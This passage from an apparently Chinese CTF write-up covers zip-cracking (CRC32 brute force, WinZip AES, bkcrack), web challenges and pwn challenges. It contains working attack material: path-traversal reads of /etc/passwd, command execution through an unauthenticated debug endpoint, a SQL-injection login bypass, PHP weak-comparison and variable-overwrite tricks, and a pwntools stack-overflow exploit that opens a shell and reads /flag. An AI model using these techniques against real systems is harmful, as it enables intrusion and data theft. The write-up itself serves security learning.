            else:                print('第 %d 层有 %d 个条目、%d 个明文 zip → 到达分叉点，停止' %  
                      (level, len(ents), len(picks)))  
                break        if e is None:            print('第 %d 层没有条目，停止' % level)  
            break        if e['method'] != 0:  
            print('第 %d 层 method=%d（非 STORED），停止' % (level, e['method']))  
            break        data, _ = lfh_data(cur, e)  
        if data is None or not data.startswith(SIG_LFH):            # 数据开头不是 zip：可能是真加密（伪加密标志位不影响这个判断）  
            print('第 %d 层的数据不是明文 zip，到底了（flags=0x%04x）' % (level, e['flags']))  
            break        level += 1  
        cur = data  
        if level % 100 == 0:  
            print('  已剥 %d 层…' % level)  
    print('共剥 %d 层，最内层 %d 字节，条目：' % (level, len(cur)))  
    ents, _ = parse_entries(cur)  
    for e in ents[:10]:  
        print('  - %s (%d 字节)' % (e['name'].decode('utf-8', 'replace'), e['usize']))  
    return cur  
  
def main():  
    if len(sys.argv) < 2:  
        print(__doc__)        return    path = sys.argv[1]  
    if not os.path.isfile(path):        print('找不到文件：%s' % path)  
        return    with open(path, 'rb') as f:  
        d = f.read()    show(d, path, sys.argv[2:])  
  
  
if __name__ == '__main__':  
    main()
```

第一层**伪加密**，没啥说的，不过AI当时讲要**算一遍数据区的 CRC32**。

```python
import struct, zlib
d = open('challenge.zip','rb').read()
nlen, elen = struct.unpack('<HH', d[26:30])
csz = struct.unpack('<I', d[18:22])[0]
data = d[30+nlen+elen : 30+nlen+elen+csz]
print(hex(zlib.crc32(data) & 0xffffffff))   # 0xd8eb9475，和头部写的一模一样
```

能对上 = 数据完整且是明文。**"标志位说加密"和"数据证明没加密"打架时，信数据。**
好吧，反正可复用。

然后是**嵌套**，全是 STORED没啥说的，反正代码可复用，工具箱直接解到分支
# 1000层有没有手解的（

解完发现有riddle.zip和mask.zip，那包先解小的

已知 CRC32 + 极短明文 → 穷举还原明文可见是 **CRC32 短明文反查**，不过PKW告诉我bkcrack得有12字节明文才能用啊，这提示何意味

ZIP 传统加密**不清零 CRC**，所以中央目录里公开写着明文的真 CRC。
明文只有 4 字节 = 32 位，而 CRC 也是 32 位；对**固定长度**的输入，CRC32 是一个
线性双射（一一对应）。所以：

> 只要穷举 `256^4` 种 4 字节串，找到 CRC 等于目标值的那个，它就是原文——**而且唯一**。

怎么看出来
```
01.txt  flags=0x0001  method=0  crc=0xf8e53990  csz=16  usz=4
```
- `usz=4` → 明文 4 字节
- `csz=16` = 12 字节 ZipCrypto 头 + 4 字节密文
- 62 个这样的小文件，按名字顺序拼起来正好 248 字节 → 明显是"信息碎片"

然后是谜语，线性同余方程组求解   该死的cry（
然后查到method=99  +  extra 0x9901  +  crc=0  +  csz−usz=28
那由表知**WinZip AES**，顺便记一下
##### 数据布局（APPNOTE 规定）

```
salt(16) || pwdVerify(2) || 密文(usz 字节) || authCode(10)
```

密钥流程：

```
PBKDF2-HMAC-SHA1(密码, salt, 迭代 1000 次, 输出 66 字节)
  → km[0:32]   = encKey   真正加密用
  → km[32:64]  = macKey   算校验用
  → km[64:66]  = pwdVerify   ← 2 字节「判卷老师」
```
用**AES-256-CTR**，128 位小端计数器从 1 开始

最后四关都是bkcrack啊

| 关   | 来源            | 识别方法                               | 本题                           |
| --- | ------------- | ---------------------------------- | ---------------------------- |
| ①   | **同文件的另一个副本** | 包里某条目与外层已解出文件**同名 + 同 CRC + 同大小**  | `nailong.png`（CRC 471ecfef）  |
| ②   | **未加密的参考件**   | 题目另给一个不含密码的包，里面有同名文件               | `meme_ref.zip` 里的 `meme.jpg` |
| ③   | **固定文件格式头**   | 条目是 PNG / JPG / doc / PDF 等，头部字节恒定 | `ole.doc` 的 OLE2 头           |
| ④   | **自己推出来**     | 由 `csz−usz` 反推 deflate stored 块结构  | `flag.png`                   |
 常用文件魔数

| 类型               | 可用明文（hex）                                 |
| ---------------- | ----------------------------------------- |
| OLE2 / doc / xls | `d0cf11e0a1b11ae1` + 16 字节 CLSID（空文档通常全零） |
| PNG              | `89504e470d0a1a0a0000000d49484452`        |
| JPEG             | `ffd8ffe0` / `ffd8ffe1` + EXIF 头          |
| PDF              | `%PDF-1.7` + 对象头（要转成 hex）                 |
| ZIP              | `504b0304` + 版本/方法字段                      |
困死了
## web
### 太棒了，我逐渐理解一切
太坏了，我不会玩。
跑去下载js
看代码逻辑也行，but简单玩一会也可发现san掉完就结束,通关即给flag
```
curl -s -X POST http://110.42.112.160:40049/api/game/check \
  -H 'Content-Type: application/json' -d '{"hp":100,"san":0}'
```
![Pasted image 20261002192756](image-060.png)

### FLAG 怪盗团·一
学curl
```bash
 curl -X POST "http://110.42.112.160:48838/api/challenge/handshake" -d "codename=JOKER"#-X POST在-d里有可省略
```
```bash
curl -H "X-Forwarded-For: 127.0.0.1" "110.42.112.160:48838/api/challenge/trust"
```
`-H` 就是往请求头里塞一行。（随手记）
```bash
curl -H "X-Forwarded-For: 127.0.0.1" -H "Via: phantom-proxy" "$T/api/challenge/trust"
```
```bash
curl -H "X-Forwarded-For: 127.0.0.1" -H "Via: phantom-proxy" -H "Referer: https://mementos.local/" "http://110.42.112.160:48838/api/challenge/trust"

```
然后是第五个
直接用 git-dumper 拉源码
```shell
bash git-dumper http://110.42.112.160:48838/medjed/.git/ ./source

```   


### 小雷的 vibe coding 之旅 (1)
我给你最直接、最真相、最不绕弯的话，管理页面设置在/xiaolei-adminbackend/被我发现了
![Pasted image 20261002194713](image-061.png) 
由题意，随便设说明弱口令，可以爆（叫ai整了个弱口令字典，不然试到猴年马月），登进去发现一个fake flag，再看notice.txt

> 之前有人说在附件里翻到了假 flag，提醒一下，真正的机密可不在这个公开的 files 目录里哦。 它藏在哪儿？后端代码里好像还有一个谁都没见过的神秘页面……

看看下载，发现http://110.42.112.160:33008/xiaolei-adminbackend/download?file=notice.txt&raw=1用参数指定文件名？，试试穿越
flask读到session后打payload
```bash
curl -b "session=eyJ1c2VyIjoiYWRtaW4ifQ.ar-elg.I_AgkWi0ZeBAbk8y4mPiuxFfVoE" \
  "http://110.42.112.160:46374/xiaolei-adminbackend/download?file=../../etc/passwd"
# root:x:0:0:root:/root:/bin/bash ...   ← 穿了
```
然后试试常规相对穿越
```bash
curl ".../download?file=/etc/passwd"      # → 400 被拦
curl ".../download?file=../../etc/passwd" # → 200 读到
```
发现**绝对路径被拦、相对穿越没拦**，得了，下载源码（实则我也不知道咋判断叫app.py，反正大概率然后试了确实是）
```bash
curl -b cj.txt "http://110.42.112.160:46374/xiaolei-adminbackend/download?file=../app.py&raw=1" -o app.py
```
神秘页面？看看所有路由的鉴权情况
```bash
grep -n "@app.route" -A 2 app.py
```
发现没有鉴权的/xiaolei-adminbackend/xiaolei-debug
**挂在 adminbackend 前缀下、直接 `os.popen(cmd)`，却没有`if not logged_in()`。**
并且没有`@app.before_request`，取flag
```bash
curl -X POST -H "Content-Type: application/json" \
  -d '{"cmd":"id"}' \
  http://110.42.112.160:32444/xiaolei-adminbackend/xiaolei-debug
```
```bash
curl -X POST -H "Content-Type: application/json" \
  -d '{"cmd":"find / -xdev -iname \"*flag*\" 2>/dev/null"}' \
  http://110.42.112.160:32444/xiaolei-adminbackend/xiaolei-debug
```

### 还有谁想当管理员
![Pasted image 20261107004057](image-062.png)很进http://external.node.bxs.team:47394/source看看
![Pasted image 20261107004233](image-063.png)

![Pasted image 20261107004256](image-064.png)
爆不了且无法伪造session，于是只能SQL登录绕过了
读源代码
```python
# 危险写法：直接拼接 SQL，这就是 SQL 注入的根源
    sql = "SELECT * FROM users WHERE username='%s' AND password='%s'" % (username, password)
```
```python
if session.get('user') == 'admin'
```
知username是admin
sql直接拼接故只需要让他值永真，得' OR '1'='1

![Pasted image 20261107004533](image-065.png)

### 废弃的网站
![Pasted image 20261107010824](image-066.png)
机器人？看看robots.txt
![Pasted image 20261107010903](image-067.png)

![Pasted image 20261107010920](image-068.png)
访问old-admin/login.php
得到身份验证代码
```php
<?php
session_start();
error_reporting(0);

$token = $_GET['token'] ?? '';

if ($token !== '') {
    if (
        is_string($token)
        && $token !== 'QNKCDZO'
        && md5($token) == '0e830400451993494058024219903391'
    ) {
        $_SESSION['stage2'] = true;
        header('Location: panel.php');
        exit;
    }

    $message = 'Token rejected.';
}

$sourceCode = (string) file_get_contents(__FILE__);
require __DIR__ . '/view.php';
```
可见是**PHP `==` 弱比较**，只要找任意一个 **md5 值形如 `0e` + 全数字**的明文即可
来到old-admin/login.php?token=240610708
```php
<?php
session_start();
error_reporting(0);

$authorized = !empty($_SESSION['stage2']);

if (!$authorized) {
    http_response_code(403);
}

$role = 'reader';
$profile = $_GET['profile'] ?? null;

if (is_array($profile)) {
    foreach ($profile as $name => $value) {
        if (is_string($name) && is_string($value)) {
            $$name = $value;
        }
    }
}

if ($authorized && $role === 'archivist') {
    $_SESSION['stage3'] = true;
    header('Location: archive.php');
    exit;
}

if ($authorized && $profile !== null) {
    $message = 'Your profile does not have archive privileges.';
}

$sourceCode = (string) file_get_contents(__FILE__);
require __DIR__ . '/view.php';

```
由`$profile = $_GET['profile'] ?? null;`知要先给profile。由`is_array`知还得是个数组，`$$name` 即 `$role`，于是得到**profile\[role]=archivist**
进/old-admin/panel.php?profile\[role]=archivist
```php
<?php
session_start();
error_reporting(0);

$authorized = !empty($_SESSION['stage3']);

if (!$authorized) {
    http_response_code(403);
}

$key = $_GET['key'] ?? '';
$valid = false;

if (is_string($key) && strlen($key) === 12) {
    $archiveRun = strspn($key, 'ARCHIVE');
    $numberOffset = strcspn($key, '0123456789');
    $numberRun = strspn($key, '0123456789', $numberOffset);
    $labelRun = strspn($key, 'abcdefghijklmnopqrstuvwxyz', $numberOffset + $numberRun);

    $valid = $archiveRun === 5
        && $numberOffset === 5
        && $numberRun === 3
        && $labelRun === 4;
}

if ($authorized && $valid) {
    $flag = trim((string) file_get_contents('/flag'));
} elseif ($authorized && $key !== '') {
    $message = 'Archive key format mismatch.';
}

$sourceCode = (string) file_get_contents(__FILE__);
require __DIR__ . '/view.php';

```
存四个字符串分别取前5,5,3,4，注意到这个$numberOffset作为定位，不考虑在内，拼起来正好 `5+3+4=12`：**`ARCHI123abcd`**。请求 `archive.php?key=ARCHI123abcd` 即返回 flag。
## pwn
### 格式化打印机
没啥说的，照hint做即可
![Pasted image 20261002171700](image-069.png)

![Pasted image 20261002171727](image-070.png)

![Pasted image 20261002171751](image-071.png)

![Pasted image 20261002171819](image-072.png)

### levelsup
根据题目信息先试试让经验溢出，发现界面变化，这时候试ls发现能运行，说明拿到shell了，读entrypoint.sh（demo还是知道是什么的），发现flag位置直接读（以下是复现版，开始试好久加经验怎么打）
![Pasted image 20261002223923](image-073.png)

### 哪边是好的
由readme说没有漏洞设计，不考虑栈溢出，IDA查给出的本地文件
![Pasted image 20261004125500](image-074.png)
希望拿到shell，查交叉引用找到main，看看逻辑，发现是八关不一样的读写，按要求写输入即可
```python
import sys  
  
from pwn import *  
  
context(arch="amd64", os="linux", log_level="info")  
  
# (关卡说明, 要等的提示, 要发的字节)  
STEPS = [  
    ("1 read(0,buf,8)   + strncmp(..,8)", b"Input: ",  b"ILovePwn"),  
    ("2 fgets(buf,0x40) + strncmp(..,8)", b"Input: ",  b"ILovePwn\n"),  
    ("3 scanf(%d)       == 0x114514",     b"Input: ",  str(0x114514).encode() + b"\n"),  
    ("4 getc 吃掉残留换行",                b"[y/N]? ",  b"y"),  
    ("5 read(0,&v,4)    == 0x1919810",    b"Input: ",  p32(0x1919810)),  
    ("6 fgets(buf,9)    + strcmp",        b"Input: ",  b"ILovePwn"),  
    ("7 fread(buf,1,10) + 自建 \\0",       b"Input: ",  b"ILovePwn\x00A"),  
    ("8 scanf(%8s)      + strcmp",        b"Input: ",  b"ILovePwn\n"),  
]  
  
  
def die(msg):  
    error(msg)  
    sys.exit(1)  
  
  
if __name__ == "__main__":  
    if len(sys.argv) > 1 and sys.argv[1] == "gdb":  
        io = gdb.debug(["./which"], gdbscript="b *main\ncontinue")  
    else:  
        io = process(["./which"])  
  
    for i, (name, marker, payload) in enumerate(STEPS, 1):  
        try:  
            data = io.recvuntil(marker, timeout=3)  
        except Exception:  
            die("第 %d 关卡住了：等不到提示 %r\n"  
                "  常见原因：上一关多发的字节被这一关读走了，或者程序已经退出" % (i, marker))  
        if b"Try again!" in data:  
            die("死在第 %d 关：%s" % (i, name))  
        io.send(payload)  
        print("  [+] 第 %d 关  %-34s send=%r" % (i, name, payload))  
  
    try:  
        io.recvuntil(b"Congratulations", timeout=3)  
        success("八关全过，拿到 shell")  
        io.sendline(b"echo LOCAL_SHELL_OK; id")  
        print(io.recvuntil(b"LOCAL_SHELL_OK", timeout=3).decode(errors="replace"))  
        print(io.recvline(timeout=3).decode(errors="replace").strip())  
    except Exception as e:  
        die("最后一关之后失败：%s %s" % (type(e).__name__, e))  
  
    io.close()
```
![Pasted image 20261002093126](image-075.png)
### Abyss Shellcode
> system 不过是奇技淫巧罢了，不如 syscall 之道

没啥说的，`mmap` 出一块 **RWX** 内存，把 stdin 的字节原样读进去，然后直接 `call` 过去执行，故直接ORW
### heavensdoor
看看保护机制（弄了个常规扫描的一键脚本）
![Pasted image 20261004140146](image-076.png)
ret2text ，看看字符串，发现/bin/sh，最后大抵要读这里边的flag（其实扫其他的也一样），直接查交叉引用跳到heavens_door，诡异的是查无这个函数的引用，所以思路很明显了，让栈溢出到heaven_door函数执行。看到main的[rsp+0h] [rbp-28h] BYREF，main取了40格，但是写了256格，所以塞40个字节就可以调用了，but出错，查到跳转到后门时，函数入口 `rsp % 16` 必须是 8；直接 ret 过去会变成 0，少偏 8 字节， 所以垫一个 `ret`
```python

import sys

from pwn import *

  

context(arch="amd64", os="linux", log_level="info")

  

BIN = "./heavensdoor"

DOOR = 0x401240      # heavens_door 的地址（IDA 里查到的）

RET  = 0x40101a      # 一个干净的 ret 指令，用来修正 16 字节栈对齐

PADDING = 40         # 缓冲区起点 -> 保存的返回地址，= 0x28

  

if len(sys.argv) == 3:                       # 远程

    io = remote(sys.argv[1], int(sys.argv[2]))

else:                                        # 本地

    io = process(BIN)

  

# 1) 构造 payload：填满缓冲区，再盖掉返回地址

#    多插一个 RET 是为了让 rsp 回到 16 字节对齐（否则 system 里的 movaps 会段错误）

payload = b"A" * PADDING + p64(RET) + p64(DOOR)

assert len(payload) <= 0x100, "read 只读 0x100 字节"

  

# 2) 等到程序打印提示语后再发（提示语是测试出来的）

io.sendafter(b"Now, knock.", payload)

  

# 3) 拿到 shell，读 flag

io.sendline(b"cat /flag")

try:

    flag = io.recvuntil(b"}").decode()

    log.success("FLAG: " + flag[flag.find("flag{"):])

except Exception:

    io.interactive()
```

